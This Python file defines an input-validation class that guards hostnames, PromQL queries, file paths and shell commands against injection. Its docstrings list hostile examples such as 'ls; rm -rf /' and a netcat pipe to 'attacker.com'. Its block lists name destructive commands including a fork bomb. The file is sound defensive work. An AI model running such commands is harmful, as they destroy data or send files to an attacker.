"""
Input Validation for OpsMind
Prevents injection attacks and validates all user inputs
"""
import re
from pathlib import Path
from typing import Any


class InputValidator:
    """
    Validate and sanitize inputs to prevent injection attacks

    All tool inputs should be validated before use in:
    - Shell commands (SSH)
    - Prometheus queries (PromQL injection)
    - File paths (directory traversal)
    - SQL queries (if applicable)
    """

    @staticmethod
    def hostname(value: str) -> str:
        """
        Validate hostname format (prevent command injection)

        Args:
            value: Hostname to validate

        Returns:
            Validated hostname

        Raises:
            ValueError: If hostname format is invalid

        Examples:
            ✅ "web-server-01", "ppfxidb1", "db.example.com"
            ❌ "server; rm -rf /", "host$(whoami)", "server`id`"
        """
        if not value:
            raise ValueError("Hostname cannot be empty")

        if len(value) > 255:
            raise ValueError("Hostname too long (max 255 characters)")

        # Only allow alphanumeric, dash, underscore, and dot
        pattern = r'^[a-zA-Z0-9\-_.]+$'
        if not re.match(pattern, value):
            raise ValueError(
                f"Invalid hostname format: '{value}'. "
                "Only alphanumeric, dash, underscore, and dot allowed."
            )

        # Block dangerous patterns
        dangerous = [';', '|', '&', '$', '`', '\n', '\r', '(', ')']
        for char in dangerous:
            if char in value:
                raise ValueError(f"Forbidden character in hostname: '{char}'")

        return value

    @staticmethod
    def promql(query: str) -> str:
        """
        Validate PromQL query (prevent injection)

        Args:
            query: PromQL query to validate

        Returns:
            Validated query

        Raises:
            ValueError: If query contains dangerous patterns

        Examples:
            ✅ "up{job='app'}", "rate(requests[5m])"
            ❌ "__system_cpu", "process_open_fds"
        """
        if not query:
            raise ValueError("PromQL query cannot be empty")

        if len(query) > 10000:
            raise ValueError("PromQL query too long (max 10000 characters)")

        # Block access to dangerous metrics
        forbidden_patterns = [
            '__',           # Internal Prometheus metrics
            'process_',     # Process metrics (security risk)
            'go_',          # Golang runtime metrics
            'promhttp_',    # Prometheus HTTP metrics
        ]

        query_lower = query.lower()
        for pattern in forbidden_patterns:
            if pattern in query_lower:
                raise ValueError(f"Forbidden pattern in PromQL query: '{pattern}'")

        # Only allow safe characters
        safe_pattern = r'^[a-zA-Z0-9_{}()\[\]\'",.<>=+\-*/ ]+$'
        if not re.match(safe_pattern, query):
            raise ValueError("PromQL query contains invalid characters")

        return query

    @staticmethod
    def file_path(path: str, allowed_base: str) -> str:
        """
        Validate file path (prevent directory traversal)

        Args:
            path: File path to validate
            allowed_base: Base directory that must contain the path

        Returns:
            Validated absolute path

        Raises:
            ValueError: If path is outside allowed directory

        Examples:
            ✅ validate_file_path("data/file.csv", "/app/data")
            ❌ validate_file_path("../../etc/passwd", "/app/data")
        """
        if not path:
            raise ValueError("File path cannot be empty")

        # Resolve to absolute path
        try:
            resolved = Path(path).resolve()
            allowed = Path(allowed_base).resolve()
        except Exception as e:
            raise ValueError(f"Invalid path: {e}")

        # Check path is within allowed base
        if not str(resolved).startswith(str(allowed)):
            raise ValueError(
                f"Path '{path}' is outside allowed directory '{allowed_base}'"
            )

        # Block dangerous filenames
        dangerous = ['..', '/etc/', '/root/', '/var/', '/usr/', '/bin/', '/sbin/']
        path_str = str(resolved)
        for pattern in dangerous:
            if pattern in path_str and pattern != str(allowed):
                raise ValueError(f"Dangerous path pattern detected: '{pattern}'")

        return str(resolved)

    @staticmethod
    def command(command: str) -> str:
        """
        Sanitize shell command (prevent command injection)

        Args:
            command: Shell command to validate

        Returns:
            Validated command

        Raises:
            ValueError: If command contains dangerous characters

        Examples:
            ✅ "systemctl status jboss", "cat /var/log/app.log"
            ❌ "ls; rm -rf /", "cat file | nc attacker.com"
        """
        if not command:
            raise ValueError("Command cannot be empty")

        if len(command) > 10000:
            raise ValueError("Command too long (max 10000 characters)")

        # Block command chaining and redirection
        forbidden_chars = [';', '|', '&', '$', '`', '\n', '\r', '>', '<']
        for char in forbidden_chars:
            if char in command:
                raise ValueError(
                    f"Forbidden character in command: '{char}'. "
                    "Command chaining, pipes, and redirection not allowed."
                )

        # Block dangerous commands
        forbidden_commands = [
            'rm -rf',
            'mkfs',
            'dd if=',
            ':(){',  # Fork bomb
            'chmod 777',
            'chown root',
        ]

        command_lower = command.lower()
        for forbidden in forbidden_commands:
            if forbidden in command_lower:
                raise ValueError(f"Forbidden command pattern: '{forbidden}'")

        return command

    @staticmethod
    def region_code(code: str, valid_regions: list) -> str:
        """
        Validate region code against allowed list

        Args:
            code: Region code to validate
            valid_regions: List of valid region codes

        Returns:
            Validated region code

        Raises:
            ValueError: If region code invalid
        """
        if not code:
            raise ValueError("Region code cannot be empty")

        code_upper = code.upper()

        if code_upper not in [r.upper() for r in valid_regions]:
            raise ValueError(
                f"Invalid region code: '{code}'. "
                f"Valid regions: {', '.join(valid_regions)}"
            )

        return code_upper

    @staticmethod
    def integer_range(value: int, min_val: int, max_val: int, name: str = "value") -> int:
        """
        Validate integer is within range

        Args:
            value: Integer to validate
            min_val: Minimum allowed value
            max_val: Maximum allowed value
            name: Name of parameter (for error messages)

        Returns:
            Validated integer

        Raises:
            ValueError: If out of range
        """
        if not isinstance(value, int):
            raise ValueError(f"{name} must be an integer")

        if value < min_val or value > max_val:
            raise ValueError(
                f"{name} must be between {min_val} and {max_val}, got {value}"
            )

        return value

    @staticmethod
    def string_length(value: str, max_length: int, name: str = "value") -> str:
        """
        Validate string length

        Args:
            value: String to validate
            max_length: Maximum allowed length
            name: Name of parameter (for error messages)

        Returns:
            Validated string

        Raises:
            ValueError: If too long
        """
        if not isinstance(value, str):
            raise ValueError(f"{name} must be a string")

        if len(value) > max_length:
            raise ValueError(
                f"{name} too long (max {max_length} chars, got {len(value)})"
            )

        return value
